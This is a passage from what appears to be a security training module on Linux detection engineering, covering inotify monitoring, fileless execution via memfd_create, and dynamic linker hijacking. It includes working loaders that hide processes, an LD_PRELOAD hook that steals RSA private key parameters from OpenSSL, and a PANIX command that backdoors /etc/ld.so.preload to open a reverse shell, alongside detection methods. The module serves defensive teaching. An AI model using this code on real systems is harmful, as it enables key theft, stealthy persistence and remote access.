The system call responsible for accessing `/proc/self/mem` has the ID `257`, which corresponds to the [openat](https://filippo.io/linux-syscall-table/#:~:text=257,openat) system call.

Splunk also allows visualization of logs related to this type of event by applying a filter on the logging key:

![Splunk search for key=watch_proc shows one linux_audit event: openat syscall by user lab_adm running hijack_got from /home/lab_adm/htb/got_hijack/hijack_got, success=yes, on host ubuntu, source /var/log/audit/audit.log.](images/module-316-014.png)


# Inode Notify (Inotify)
---

<div class="card bg-light">
    <div class="card-body">
         <p class="mb-0">Please use the target system spawned in the <strong>previous section</strong>. If you haven't already, go back and click "<code>Click here to spawn the target system!</code>". Then SSH into that Target IP using the provided credentials. The vast majority of actions and commands covered from this point until the end of the section can be performed inside that spawned target, which offers a more comprehensive grasp of the topics presented.</p>
    </div>
</div>

<u>Within the test VM, we can locate the compiled sample program and tools at the following paths:</u>

- **ld_preload_check.py**: `/home/lab_adm/htb/inotify/ld_preload_check.py`
- **ld_preload_check.c**: `/home/lab_adm/htb/inotify/ld_preload_check.c`
- **panix.sh**: `/home/lab_adm/htb/PANIX/panix.sh`

---

## What are Inode Notifications on Linux?

[Inotify](https://en.wikipedia.org/wiki/Inotify) is a robust Linux kernel subsystem that enables real-time monitoring of filesystem events, providing an interface for user-level processes to detect actions such as `file accesses`, `modifications`, `creations`, `deletions`, or `attribute changes`. This mechanism is critical for threat detection and detection engineering, as it facilitates the immediate identification of suspicious filesystem activities, such as unauthorized changes to critical files like `/etc/ld.so.preload` or unexpected modifications in sensitive directories.

The following table summarizes the key inotify events and their descriptions:

| Event                     | Description                                               |
|---------------------------|-----------------------------------------------------------|
| `IN_ACCESS`               | The file was accessed for reading.                        |
| `IN_MODIFY`               | The file was modified.                                    |
| `IN_ATTRIB`               | The file’s attributes (e.g., permissions) were changed.    |
| `IN_OPEN`                 | The file was opened.                                      |
| `IN_CLOSE_WRITE`          | The file was closed after being opened for writing.       |
| `IN_CLOSE_NOWRITE`        | The file was closed after being opened for reading.       |
| `IN_MOVED_FROM` / `IN_MOVED_TO` | The file was moved or renamed.                            |
| `IN_DELETE_SELF`          | The monitored file itself was deleted.                    |
| `IN_DELETE`               | A file was deleted in the monitored directory.            |
| `IN_CREATE`               | A file was created in the monitored directory.            |

---

## Dynamic Linking Hijacking Detection

Inotify is instrumental in detecting filesystem-related Tactics, Techniques, and Procedures (TTPs), such as Dynamic Linking Hijacking, where an attacker modifies `/etc/ld.so.preload` to inject malicious shared libraries into processes. By monitoring critical files, inotify can alert on suspicious activities that may indicate an attack. The following examples demonstrate how to use inotify to monitor `/etc/ld.so.preload` for access and modification events using both Python and C implementations.

### Python Implementation

The Python script below leverages the `inotify` library to monitor `/etc/ld.so.preload` for access and modification events, providing a simple yet effective way to detect potential hijacking attempts:

```python
import inotify.adapters
import os

def monitor_ld_preload():
    target_files = [
        "/etc/ld.so.preload"
    ]
    
    # Initialize inotify
    i = inotify.adapters.Inotify()
    
    # Add watches for all target files that exist
    watched = []
    for f in target_files:
        if os.path.exists(f):
            i.add_watch(f)
            watched.append(f)
            print(f"Monitoring {f} for access and modification events...")
        else:
            print(f"Warning: {f} does not exist and will not be monitored.")
    
    try:
        for event in i.event_gen(yield_nones=False):
            (header, type_names, watch_path, filename) = event
            event_types = ", ".join(type_names)
            print(f"Event: {event_types} on {watch_path}/{filename}")
                
    except KeyboardInterrupt:
        print("\nMonitoring stopped.")
    finally:
        for f in watched:
            i.remove_watch(f)

if __name__ == "__main__":
    monitor_ld_preload()
```

This script initializes an inotify instance, adds a watch for `/etc/ld.so.preload`, and continuously monitors for events like `IN_MODIFY` or `IN_ACCESS`. If the file is modified, it prints the event details, which could indicate a potential dynamic linking hijacking attempt.

Running the script and simulating an attack with a shell script like `panix.sh` produces the following output:

```shell
lab_adm@ubuntu:~/htb/inotify$ python3 ./ld_preload_check.py

Monitoring /etc/ld.so.preload for access and modification events...
Event: IN_MODIFY on /etc/ld.so.preload/
Event: IN_MODIFY on /etc/ld.so.preload/
```

In a separate terminal, the `panix.sh` script simulates a dynamic linking hijacking attack by compiling a malicious shared library and adding it to `/etc/ld.so.preload`.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">Note: The <code>panix.sh</code> script generates C source for a malicious shared library, compiles it into a .so, installs the library on the filesystem, and adds it to <code>/etc/ld.so.preload</code> for persistence. The "Dynamic Linker Hijacking - T1574.006" section covers this technique in more detail.</p>
    </div>
</div>


```shell
lab_adm@ubuntu:~/htb/PANIX$ sudo ./panix.sh --ld-preload --ip 10.129.201.127 --port 4444 --binary /usr/bin/apt

LD_PRELOAD source code created: /tmp/preload/preload_backdoor.c
LD_PRELOAD shared object compiled successfully: /lib/preload_backdoor.so
[+] Backdoor added to /etc/ld.so.preload for persistence.
[+] Execute the binary /usr/bin/apt to trigger the reverse shell.
```

This output shows that `/etc/ld.so.preload` was modified, triggering the inotify events captured by the Python script and indicating a potential attack.

---

### C Implementation

For a lower-level approach, the following C program uses the `inotify` API directly to monitor `/etc/ld.so.preload` for access and modification events:

```c
#include <stdio.h>
#include <stdlib.h>
#include <sys/inotify.h>
#include <unistd.h>
#include <errno.h>

#define EVENT_SIZE (sizeof(struct inotify_event))
#define BUF_LEN (1024 * (EVENT_SIZE + 16))

int main(int argc, char *argv[]) {
    const char *target_file = "/etc/ld.so.preload";
    int fd, wd;
    char buffer[BUF_LEN];

    // Initialize inotify
    fd = inotify_init();
    if (fd < 0) {
        perror("inotify_init");
        return 1;
    }

    // Add watch for the target file
    wd = inotify_add_watch(fd, target_file, IN_MODIFY | IN_ACCESS);
    if (wd < 0) {
        perror("inotify_add_watch");
        close(fd);
        return 1;
    }

    printf("Monitoring %s for access and modification events...\n", target_file);

    // Event loop
    while (1) {
        int length = read(fd, buffer, BUF_LEN);
        if (length < 0) {
            perror("read");
            break;
        }

        int i = 0;
        while (i < length) {
            struct inotify_event *event = (struct inotify_event *)&buffer[i];

            // For a single file, event->len is usually 0
            if (event->mask & IN_MODIFY) {
                printf("Event: IN_MODIFY on %s\n", target_file);
            }
            if (event->mask & IN_ACCESS) {
                printf("Event: IN_ACCESS on %s\n", target_file);
            }

            i += EVENT_SIZE + event->len;
        }
    }

    // Cleanup
    inotify_rm_watch(fd, wd);
    close(fd);
    return 0;
}
```

This C program initializes an inotify instance, adds a watch for `/etc/ld.so.preload`, and enters an event loop to detect modifications or accesses. It prints event details when triggered, similar to the Python script but with direct access to the inotify API.

We will compile and run the program:

```shell
lab_adm@ubuntu:~/htb/inotify$ gcc ld_preload_check.c -o ld_preload_check

lab_adm@ubuntu:~/htb/inotify$ ./ld_preload_check

Monitoring /etc/ld.so.preload for access and modification events...
Event: IN_MODIFY on /etc/ld.so.preload
```

This output confirms that the program detects modifications to `/etc/ld.so.preload`, mirroring the Python script's functionality but using native system calls for efficiency.


# Fileless Process Execution - T1620
---

<div class="card bg-light">
    <div class="card-body">
         <p class="mb-0">Please use the target system spawned in one of the <strong>previous sections</strong>. If you haven't already, go back and click "<code>Click here to spawn the target system!</code>". Then SSH into that Target IP using the provided credentials. The vast majority of actions and commands covered from this point until the end of the section can be performed inside that spawned target, which offers a more comprehensive grasp of the topics presented.</p>
    </div>
</div>


<u>Within the test VM, we can locate the compiled sample program, and tools at the following paths:</u>

- **fileless_poc.py**: `/home/lab_adm/htb/fileless/fileless_poc.py`
- **fileless_poc.c**: `/home/lab_adm/htb/fileless/fileless_poc.c`
- **fileless_poc**: `/home/lab_adm/htb/fileless/fileless_poc`
- **dummy.c**: `/home/lab_adm/htb/fileless/dummy.c`
- **dummy**: `/home/lab_adm/htb/fileless/dummy`
- **msfpayload**: `/home/lab_adm/htb/fileless/msfpayload`

---

Fileless process execution is a significant technique that involves running a process directly in memory without writing to disk, thereby evading certain file system-based monitoring tools. On Windows, methods like [reflective PE injection](https://powersploit.readthedocs.io/en/latest/CodeExecution/Invoke-ReflectivePEInjection/) involve mapping an executable into memory, performing relocations, and resolving imports in user space before triggering its entry point (e.g., by creating a thread or dereferencing its address). On Linux, much of this work can be delegated to the kernel and dynamic linker: [memfd_create](https://man7.org/linux/man-pages/man2/memfd_create.2.html) generates an anonymous in-memory "file," returning a [file descriptor](https://en.wikipedia.org/wiki/File_descriptor) that can be written to (e.g., by downloading a payload from a remote server) and executed using [execve](https://man7.org/linux/man-pages/man2/execve.2.html). Thus, the kernel and ld.so handle segment mapping, relocations, and symbol resolution, just as they would for an ELF file on disk.

This is not strictly an injection technique, as it does not involve corrupting the memory of a local or remote process to execute the reflectively loaded ELF. However, it is still relevant since it can be used in complex injection workflows (e.g., a process reflectively loads another process that then performs code injection into a target process) and supports bypassing potential monitoring tools in place.

### Python Implementation

Let's examine in detail how this technique can be practically implemented in Python and then in C. The following Python script demonstrates how this technique can be achieved in a relatively small number of lines. The script begins by defining constants for the `memfd_create` system call ID ([319](https://syscalls.mebeim.net/?table=x86/64/x64/latest#:~:text=0x13f-,memfd_create,-__x64_sys_memfd_create)) and the [MFD_CLOEXEC](https://man7.org/linux/man-pages/man2/memfd_create.2.html#:~:text=of%20memfd_create()%3A-,MFD_CLOEXEC,-Set%20the%20close) flag that ensures that the file descriptor is closed upon execution. Then, by using the `ctypes` Python library, the script invokes `memfd_create` to create an anonymous in-memory file, returning a file descriptor stored in `fd`. The ELF binary's content is then written from disk into the in-memory file descriptor using `write`. Finally, the script constructs a path to the in-memory resident file via the `/proc/<pid>/fd/...` pseudo file path and uses `execve` to execute it. 

```py
import os
import sys
import ctypes

SYS_memfd_create = 319  # System call number for memfd_create on x86_64
MFD_CLOEXEC = 0x0001    # Close the file descriptor upon exec

elf_path = './dummy' 

fd = ctypes.CDLL(None).syscall(SYS_memfd_create, b'', MFD_CLOEXEC)
if fd < 0:
    raise OSError("memfd_create failed")

with open(elf_path, 'rb') as f:
    elf_data = f.read()

os.write(fd, elf_data)

exec_path = f'/proc/{os.getpid()}/fd/{fd}'
os.execve(exec_path, [exec_path], os.environ)
```

Here, the script seeks in-memory execution of the ELF-formatted file `dummy`, that is located under the same directory as the script. This program simply displays a message, and waits for user input before exiting. 

```shell
lab_adm@ubuntu:~/htb/fileless$ python3.11 ./fileless_poc.py

Waiting... 
```

When we attempt to search for the execution with `ps aux` in another terminal, no running process with this name is found, illustrating at first glance the stealthiness of this technique:

```shell
lab_adm@ubuntu:~/htb/fileless$ ps aux | grep dummy -i
lab_adm   387932  0.0  0.0   6320   732 pts/4    S+   23:25   0:00 grep --color=auto dummy -i
```

### Equivalent in C

The following code implements the fileless process execution technique in C for loading a binary whose path is passed as an argument (`argv[1]`) to the program. The program incorporates all the aspects seen previously in the Python script, i.e., using the `memfd_create` system call to create an anonymous in-memory file descriptor, reading the target ELF file, and writing its contents to the file descriptor via `write`, and then using `execve` to execute its procfs path. The `fseek` and `ftell` functions are used here to, respectively, move the file pointer to the end of the ELF binary file (`SEEK_END`) and determine its size. The `rewind` function resets the file pointer to the very beginning of the ELF file.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">The source code demonstrated here is contained in the file <code>/home/lab_adm/htb/fileless/fileless_poc.c</code>.</p>
    </div>
</div>

```c
#define _GNU_SOURCE
#include <unistd.h>
#include <sys/syscall.h>
#include <sys/mman.h>
#include <sys/types.h>
#include <sys/stat.h>
#include <fcntl.h>
#include <stdlib.h>
#include <stdio.h>
#include <string.h>
#include <errno.h>

#ifndef MFD_CLOEXEC
#define MFD_CLOEXEC 0x0001U
#endif

int main(int argc, char *argv[], char *envp[]) {

    if (argc < 2) {
        fprintf(stderr, "Usage: %s <elf_binary>\n", argv[0]);
        return 1;
    }

    const char *elf_path = argv[1];

    // Step 1: memfd_create
    int fd = syscall(SYS_memfd_create, "", MFD_CLOEXEC);
    if (fd == -1) {
        perror("memfd_create");
        return 1;
    }

    // Step 2: read the ELF binary
    FILE *f = fopen(elf_path, "rb");
    if (!f) {
        perror("fopen");
        return 1;
    }
    fseek(f, 0, SEEK_END);          
    long size = ftell(f);              
    rewind(f);                      

    char *buffer = malloc(size);
    if (!buffer) {
        perror("malloc");
        fclose(f);
        return 1;
    }
    if (fread(buffer, 1, size, f) != (size_t)size) {
        perror("fread");
        fclose(f);
        free(buffer);
        return 1;
    }
    fclose(f);

    // Step 3: write into the fd

    printf("Writing %ld bytes to fd %d\n", size, fd);
    printf("Buffer address: %p\n", buffer);

    if (write(fd, buffer, size) != size) {
        perror("write");
        free(buffer);
        return 1;
    }

    free(buffer);

    // Step 4: build the path /proc/self/fd/<fd>
    char path[64];
    snprintf(path, sizeof(path), "/proc/self/fd/%d", fd);

    // Step 5: execve
    char *const newargv[] = { path, NULL };
    if (execve(path, newargv, envp) == -1) {
        perror("execve");
        return 1;
    }

    return 0;
}
```

The program is compiled with `gcc` and then executed to run an in-memory instance of `dummy`:

```shell
lab_adm@ubuntu:~/htb/fileless$ gcc fileless_poc.c -o fileless_poc

lab_adm@ubuntu:~/htb/fileless$ ./fileless_poc ./dummy
Writing 16744 bytes to fd 3
Buffer address: 0x55da1cdf6490
Waiting... 
```

The `dummy` program is now running, yet it cannot be seen in the process list using `ps aux`, nor with other tools such as `top`, `pstree`, `pgrep`, or similar tools.

The following command inspects the memory region of all actively running processes on the system in a more radical way by retrieving all processes under `/proc` and inspecting their memory mappings. The various permissions (`r--p`, `r-xp`, `rw-p`) correspond to the typical ELF segment permissions (code, data), with "(deleted)" indicating the absence of a disk file, confirming the effective fileless execution of an ELF file.

```shell
lab_adm@ubuntu:~$ sudo cat /proc/*/maps 2>/dev/null | grep "deleted"

55e6a977d000-55e6a977e000 r--p 00000000 00:01 2406474                    /memfd: (deleted)
55e6a977e000-55e6a977f000 r-xp 00001000 00:01 2406474                    /memfd: (deleted)
55e6a977f000-55e6a9780000 r--p 00002000 00:01 2406474                    /memfd: (deleted)
55e6a9780000-55e6a9781000 r--p 00002000 00:01 2406474                    /memfd: (deleted)
55e6a9781000-55e6a9782000 rw-p 00003000 00:01 2406474                    /memfd: (deleted)
```

It is evident that a straightforward and effective detection method for fileless process execution involves monitoring the `memfd_create` system call using tools such as `auditd`, kernel tracepoints, or an eBPF module. It can also be valuable to trace related or surrounding system calls; if `memfd_create` is followed by a `write` operation on the descriptor and the pseudo-file `/proc/self/fd/3` is executed via `execve`, then the indicator of compromise (IOC) for fileless process execution is likely confirmed.

This [EclecticIQ report](https://blog.eclecticiq.com/china-nexus-nation-state-actors-exploit-sap-netweaver-cve-2025-31324-to-target-critical-infrastructures) on UNC5174's exploitation of SAP NetWeaver (CVE-2025-31324) highlights how the Chinese-linked group abuses `memfd_create` to execute the VShell RAT filelessly for stealthy persistence in critical infrastructure. After deploying a Webshell, a Bash script fetches the [SNOWLIGHT](https://malpedia.caad.fkie.fraunhofer.de/details/elf.snowlight) binary, which uses `memfd_create` to create an in-memory file descriptor, writes the XOR-decrypted VShell ELF binary into it, and executes it via `fexecve` without disk writes. Disguised as a kernel process (`kworker/0:2`), this method allowed to evade filesystem-based detection tools and enables WebSocket-based C2 espionage with minimal forensic leftovers.


# Dynamic Linker Hijacking - T1574.006
---

<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". 
				   Then, let's SSH into the Target IP using the provided credentials. 
				   The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>

<u>Within the test VM, we can locate the compiled sample program, and tools at the following paths:</u>

- **rsa_wizard.c**: `/home/lab_adm/htb/ld_preload/rsa_wizard.c`
- **rsa_wizard.so**: `/home/lab_adm/htb/ld_preload/rsa_wizard.so`
- **rsa_construct.py**: `/home/lab_adm/htb/ld_preload/rsa_construct.py`
- **panix.sh**: `/home/lab_adm/htb/PANIX/panix.sh`

---

Dynamic linker hijacking ([T1574.006](https://attack.mitre.org/techniques/T1574/006/)) on Linux is an attack where adversaries manipulate the dynamic loader’s configuration (for example, via environment variables like `LD_PRELOAD` or system files such as `/etc/ld.so.preload`) to force malicious shared libraries to load before legitimate ones, in order to intercept or override functions and thereby execute code stealthily, maintain persistence, escalate privileges, or evade defenses.

The `ldd` tool allows us to see the binary's runtime dependencies and the shared libraries, which an executable or shared object (`.so`) requires. Here, `ldd` shows that `program` depends on `linux-vdso.so.1`, `libc.so.6`, and `ld-linux-x86-64.so.2`. 

```shell
lab_adm@ubuntu:~/htb/elf_101$ ldd ./program

        linux-vdso.so.1  (0x00007ffc68095000)
        libc.so.6 => /lib/x86_64-linux-gnu/libc.so.6 (0x00007f07758e7000)
        /lib64/ld-linux-x86-64.so.2 (0x00007f0775aea000)
```

The `nm` command displays the dynamic symbol table of an executable, meaning the symbols it references or provides. The `-D` option tells `nm` to show only the dynamic symbols. In the following example, `nm` reveals that the `/lib/x86_64-linux-gnu/libcrypto.so.1.1` shared library provides numerous functions related to X.509 certificate configuration handling:

```shell
lab_adm@ubuntu:~/htb/elf_101$ nm -D /lib/x86_64-linux-gnu/libcrypto.so.1.1 | grep -i 'X509'

<SNIP>

00000000001fb580 T X509_VERIFY_PARAM_lookup
00000000001faf40 T X509_VERIFY_PARAM_move_peername
00000000001fabe0 T X509_VERIFY_PARAM_new
00000000001fb3c0 T X509_VERIFY_PARAM_set1
00000000001fafb0 T X509_VERIFY_PARAM_set1_email
00000000001faed0 T X509_VERIFY_PARAM_set1_host
00000000001fafd0 T X509_VERIFY_PARAM_set1_ip
00000000001fb3f0 T X509_VERIFY_PARAM_set1_ip_asc
00000000001fac50 T X509_VERIFY_PARAM_set1_name
00000000001fadd0 T X509_VERIFY_PARAM_set1_policies
00000000001fad50 T X509_VERIFY_PARAM_set_auth_level
00000000001fad40 T X509_VERIFY_PARAM_set_depth
00000000001faca0 T X509_VERIFY_PARAM_set_flags
00000000001faf10 T X509_VERIFY_PARAM_set_hostflags
00000000001fad10 T X509_VERIFY_PARAM_set_inh_flags
00000000001fad20 T X509_VERIFY_PARAM_set_purpose
00000000001fad70 T X509_VERIFY_PARAM_set_time
00000000001fad30 T X509_VERIFY_PARAM_set_trust
00000000001fb610 T X509_VERIFY_PARAM_table_cleanup
```

---
## LD_PRELOAD 

The first technique for performing dynamic function hijacking on Linux involves using the [LD_PRELOAD](https://www.baeldung.com/linux/ld_preload-trick-what-is) environment variable. This technique is well-known and widely used for function injection and hooking. Debugging tools like [Valgrind](https://valgrind.org/) also leverage `LD_PRELOAD` to gain detailed insight into a process's behavior, enabling easy monitoring of its memory allocation and deallocation activities. In the following example, we will apply the `LD_PRELOAD` method to intercept parameters used in computing an [RSA](https://www.geeksforgeeks.org/computer-networks/rsa-algorithm-cryptography/) private/public key pair and extract them to construct a `second private key` ourselves.

### Reconstruct an RSA Private Key from Intercepted Parameters

First, to effectively target the functions we need to intercept, we will list the library calls made by OpenSSL during the generation of an RSA key pair using the `genrsa` option. The output from `ltrace` will be redirected to the file `openssl_libcalls.txt`.

```shell
lab_adm@ubuntu:~/htb/elf_101$ ltrace -o openssl_libcalls.txt openssl genrsa -out original_private_key.pem 1024 

Generating RSA private key, 1024 bit long modulus (2 primes)
................+++++
........+++++
e is 65537 (0x010001)
```

Now that we have captured all the calls made during the creation of an RSA key pair, let's focus on the library function calls specific to RSA. We can naively search for entries containing the string "rsa" using `grep`:

```shell
lab_adm@ubuntu:~/htb/ld_preload$ grep -i "rsa" ./openssl_libcalls.txt

strcmp("genpkey", "genrsa")                                                             = -2
strcmp("rsautl", "s_client")                                                            = -1
strcmp("rsa", "rsautl")                                                                 = -117
strcmp("rehash", "rsa")                                                                 = -14
strcmp("req", "rsa")                                                                    = -14
strcmp("genrsa", "help")                                                                = -1
strcmp("genrsa", "s_server")                                                            = -12
strcmp("rsa", "s_server")                                                               = -1
strcmp("rsautl", "s_server")                                                            = -1
strncmp("genrsa", "genrsa", 8)                                                          = 0
strlen("genrsa")                                                                        = 6
strncpy(0x561cd6e72360, "genrsa", 39)                                                   = 0x561cd6e72360
RSA_new(0x7fe9a225b7d0, 0x7ffea866ccb0, 61, 0)                                          = 0x561cefe5bb20
RSA_generate_multi_prime_key(0x561cefe5bb20, 1024, 2, 0x561cefe5bb00 <unfinished ...>
<... RSA_generate_multi_prime_key resumed> )                                            = 1
RSA_get0_key(0x561cefe5bb20, 0, 0x7ffea866d5d8, 0)                                      = 0x561cefe5bcf0
PEM_write_bio_RSAPrivateKey(0x561cefe56850, 0x561cefe5bb20, 0, 0)                       = 1
RSA_free(0x561cefe5bb20, 0, 0x561cefe5baf0, 0)
```

We identified a relevant function call: [RSA_generate_multi_prime_key](https://manpages.debian.org/experimental/libssl-doc/RSA_generate_multi_prime_key.3ssl.en.html). This function is provided by OpenSSL.

```c
int RSA_generate_multi_prime_key(RSA *rsa, int bits, int primes, BIGNUM	*e, BN_GENCB *cb);
```

According to its documentation: "`RSA_generate_multi_prime_key` generates a multi-prime RSA key pair and stores it in the RSA structure provided in `rsa`. The number of primes is given by the primes parameter. \[...\] The modulus size will be of length `bits`, the number of primes to form the modulus will be primes, and the public exponent will be e. \[...\] The exponent is an odd number, typically 3, 17, or 65537."

The function computes the specified number of prime factors to form the modulus of the given bit length, calculates the public exponent `e`, performs necessary derivations, and stores all of the values directly in the [RSA](https://docs.openssl.org/1.0.2/man3/rsa/) structure that is provided among the function's parameters.

```c
struct
       {
       BIGNUM *n;              // public modulus
       BIGNUM *e;              // public exponent
       BIGNUM *d;              // private exponent
       BIGNUM *p;              // secret prime factor
       BIGNUM *q;              // secret prime factor
       BIGNUM *dmp1;           // d mod (p-1)
       BIGNUM *dmq1;           // d mod (q-1)
       BIGNUM *iqmp;           // q^-1 mod p
       // ...
       };
RSA
```

To reconstruct the private key, we will only need the modulus `n`, the public exponent `e`, and the private exponent `d`. We will later use a Python script to automate the reconstruction of the private key from these three integers. First, however, we need to craft the library we will inject into the `openssl` command during RSA key generation to extract the parameters from the RSA structure.

The following code (`/home/lab_adm/htb/ld_preload/rsa_wizard.c`) represents the dynamic library that we will later inject into OpenSSL. Here, the shared library's purpose is to hook the `RSA_generate_multi_prime_key` function, capture the values stored in the `RSA` structure, and write them to `/tmp/rsa_keys.log`. To ensure the RSA structure is populated with the correct values, we need to call the original `RSA_generate_multi_prime_key` function. Thus, we will declare a function pointer that matches the exact parameter types and return type of the original function, which will be used to store the original `RSA_generate_multi_prime_key` function address. This address will later be resolved using the `dlsym` function.

The `RTLD_NEXT` instructs `dlsym` to look for the next occurrence of the symbol in the shared library search order, `skipping the current library`. This way, the address of `RSA_generate_multi_prime_key` that will be returned will be the one from `libcrypto.so.1.1`.

`extract_rsa_parameters` will retrieve the needed values from the `RSA` structure and output them to the file `/tmp/rsa_keys.log`. You'll notice the use of the [BN_bn2hex](https://linux.die.net/man/3/bn_bn2hex) function, which converts a BIGNUM to its hexadecimal form, simplifying the data format for the subsequent reconstruction of the private key.

```c
#define _GNU_SOURCE
#include <dlfcn.h>
#include <openssl/rsa.h>
#include <openssl/bn.h>
#include <stdio.h>
#include <stdlib.h>

static int (*original_RSA_generate_multi_prime_key)(RSA *rsa, int bits, int primes, BIGNUM *e, BN_GENCB *cb) = NULL;

int RSA_generate_multi_prime_key(RSA *rsa, int bits, int primes, BIGNUM *e_param, BN_GENCB *cb) {
    printf("[+] RSA_generate_multi_prime_key HOOK ACTIVATED!\n");
    
    if (!original_RSA_generate_multi_prime_key) {
        original_RSA_generate_multi_prime_key = dlsym(RTLD_NEXT, "RSA_generate_multi_prime_key");
    }
    
    int result = original_RSA_generate_multi_prime_key(rsa, bits, primes, e_param, cb);
    extract_rsa_parameters(rsa, bits, primes);
    return result;
}

void extract_rsa_parameters(RSA *rsa, int bits, int primes) {
    const BIGNUM *n = NULL, *e = NULL, *d = NULL;
    const BIGNUM *p = NULL, *q = NULL;
    
    RSA_get0_key(rsa, &n, &e, &d);
    RSA_get0_factors(rsa, &p, &q);
    
    FILE *f = fopen("/tmp/rsa_keys.log", "a");
    if (f) {
        fprintf(f, "=== RSA KEY INTERCEPTION ===\n");
        fprintf(f, "Bits: %d, Primes: %d\n", bits, primes);
        
        char *n_hex = BN_bn2hex(n);
        char *e_hex = BN_bn2hex(e);
        char *d_hex = BN_bn2hex(d);
        
        fprintf(f, "n: %s\n", n_hex);
        fprintf(f, "e: %s\n", e_hex);
        fprintf(f, "d: %s\n", d_hex);
        fprintf(f, "=======================\n\n");
        
        OPENSSL_free(n_hex);
        OPENSSL_free(e_hex);
        OPENSSL_free(d_hex);
        fclose(f);
    }
}

__attribute__((constructor)) void init() {
    printf("[+] Dual RSA Interceptor Loaded!\n");
}
```

The `rsa_wizard.so` shared object can then be built using `gcc` as follows:

```shell
lab_adm@ubuntu:~/htb/ld_preload$ gcc -shared -fPIC -o rsa_wizard.so rsa_wizard.c -lssl -lcrypto -ldl 2>/dev/null 
```

Once the shared object is compiled, we use `LD_PRELOAD` to inject it into `openssl` before the generation of the RSA key pair occurs:

```shell
lab_adm@ubuntu:~/htb/ld_preload$ LD_PRELOAD=./rsa_wizard.so openssl genrsa -out original_private_key.pem 1024

[+] Dual RSA Interceptor Loaded!
Generating RSA private key, 1024 bit long modulus (2 primes)
[+] RSA_generate_multi_prime_key HOOK ACTIVATED!
........+++++
...............+++++
e is 65537 (0x010001)
```

We immediately notice that the values intercepted via `RSA_generate_multi_prime_key` have been successfully written to the newly created file `/tmp/rsa_keys.log`. 

```shell
lab_adm@ubuntu:~/htb/ld_preload$ cat /tmp/rsa_keys.log 

=== RSA KEY INTERCEPTION ===
Bits: 1024, Primes: 2
n: A2FA58A769C19DEB9B32E6B87EBE12C46BF636535638DCFF9649701A161946CBE063CA0C5F7E2B5DAD1623DCA557B0E71EA04D04075B3749C06F173ED0348AF55BA2253CA5F85D977D56515D47987D0409383FD4E2F61DAB576FB2922BB56B190CCFF00BC7B88E5BFAE4DEED1964327E03E7C792D2556C31CBF411204A5FE649
e: 010001
d: 9A2DF9968F1EE2B5D441C830FB7DF72528F9689558393D20F1DD11972C16C779F212953F354B97DCEBF4C90260CCDF8715DB1260E050B3B22AC12D9D77BC6D4383C0DC924DF092AFD3CABA6D5F359F7FF1B0390972140A34445153BC49559EF12B9854C8769C62B30DCC11275B03FDDE9B395F276CEDC0C5E17DE7DE22BEEB3D
=======================
```

Now that we have extracted the values of `n`, `e`, and `d`, we can reconstruct a private key using these parameters with a simple Python script utilizing the `Crypto` library. All we need to do is place the intercepted values into the appropriate variables. The script will output the reconstructed private key in `reconstructed_private_key.pem`.

```python
from Crypto.PublicKey import RSA

# Intercepted parameters
n = int("A2FA58A769C19DEB9B32E6....", 16)
e = int("010001", 16)
d = int("9A2DF9968F1EE2B5D441C8....", 16)

# Construct RSA key
key = RSA.construct((n, e, d))

# Export to PEM
pem = key.export_key()

# Save to file
with open("reconstructed_private_key.pem", "wb") as f:
    f.write(pem)

print("Private key reconstructed and saved to reconstructed_private_key.pem")
```

Subsequently, when executing the Python script, we will have reconstructed the private key.

```shell
lab_adm@ubuntu:~/htb/ld_preload$ python3 ./rsa_construct.py

Private key reconstructed and saved to reconstructed_private_key.pem
```

Now that we have both the original and the reconstructed RSA private keys, we can create an encrypted file and check if decrypting it with the reconstructed key will work. In our case, the `secret_file.txt` file is encrypted using the public key derived from the private key initially generated by the `openssl` command.

```shell
lab_adm@ubuntu:~/htb/ld_preload$ echo "Super secret file, do not disclose! Chhht!" > secret_file.txt

lab_adm@ubuntu:~/htb/ld_preload$ openssl rsa -in original_private_key.pem -pubout -out public_key.pem
writing RSA key

lab_adm@ubuntu:~/htb/ld_preload$ openssl rsautl -encrypt -in secret_file.txt -pubin -inkey public_key.pem -out secret_file.enc
```

The reconstructed private key successfully decrypts the encrypted message, just as the original private key does.

```shell
lab_adm@ubuntu:~/htb/ld_preload$ openssl rsautl -decrypt -in secret_file.enc -inkey original_private_key.pem  -out decrypted_original.txt

lab_adm@ubuntu:~/htb/ld_preload$ cat decrypted_original.txt 
Super secret file, do not disclose! Chhht!

lab_adm@ubuntu:~/htb/ld_preload$ openssl rsautl -decrypt -in secret_file.enc -inkey reconstructed_private_key.pem -out decrypted_reconstructed.txt

lab_adm@ubuntu:~/htb/ld_preload$ cat decrypted_reconstructed.txt 
Super secret file, do not disclose! Chhht!
```

---

## Dynamic Linker Hijacking via ld.so.preload

The second Dynamic Loader Hijacking method we will delve into involves leveraging the `/etc/ld.so.preload` file. `/etc/ld.so.preload` is a special configuration file that allows an attacker with administrative privileges to specify shared objects to be loaded before other libraries.

In order to reproduce the attack, we will use the persistence tool [PANIX](https://github.com/Aegrah/PANIX), which enables dynamic linking hijacking by writing to `/etc/ld.so.preload`. The tool automatically generates and compiles a shared object before adding its path to `/etc/ld.so.preload`. The shared object ensures it only attaches when a specific process is executed. In this case, we are targeting the `apt` utility. When the `apt` command is executed, a reverse shell will be established to the specified IP address and port

```shell
lab_adm@ubuntu:~/htb/PANIX$ sudo ./panix.sh --ld-preload --ip 10.129.201.127 --port 4444 --binary /usr/bin/apt

LD_PRELOAD source code created: /tmp/preload/preload_backdoor.c
LD_PRELOAD shared object compiled successfully: /lib/preload_backdoor.so
[+] Backdoor added to /etc/ld.so.preload for persistence.
[+] Execute the binary /usr/bin/apt to trigger the reverse shell.
```

We can subsequently execute the `apt` command, which runs normally. 

```shell
root@ubuntu:~# sudo apt update

Hit:1 http://ppa.launchpad.net/deadsnakes/ppa/ubuntu focal InRelease
Hit:2 http://gb.archive.ubuntu.com/ubuntu focal InRelease
Get:3 http://gb.archive.ubuntu.com/ubuntu focal-updates InRelease [128 kB]
Get:4 http://gb.archive.ubuntu.com/ubuntu focal-backports InRelease [128 kB]

<SNIP>
```

But in addition to this, an incoming connection is successfully established, and a reverse shell connection is promptly initiated on the listening port:

```shell
lab_adm@ubuntu:~$ nc -nlvp 4444

Listening on 0.0.0.0 4444
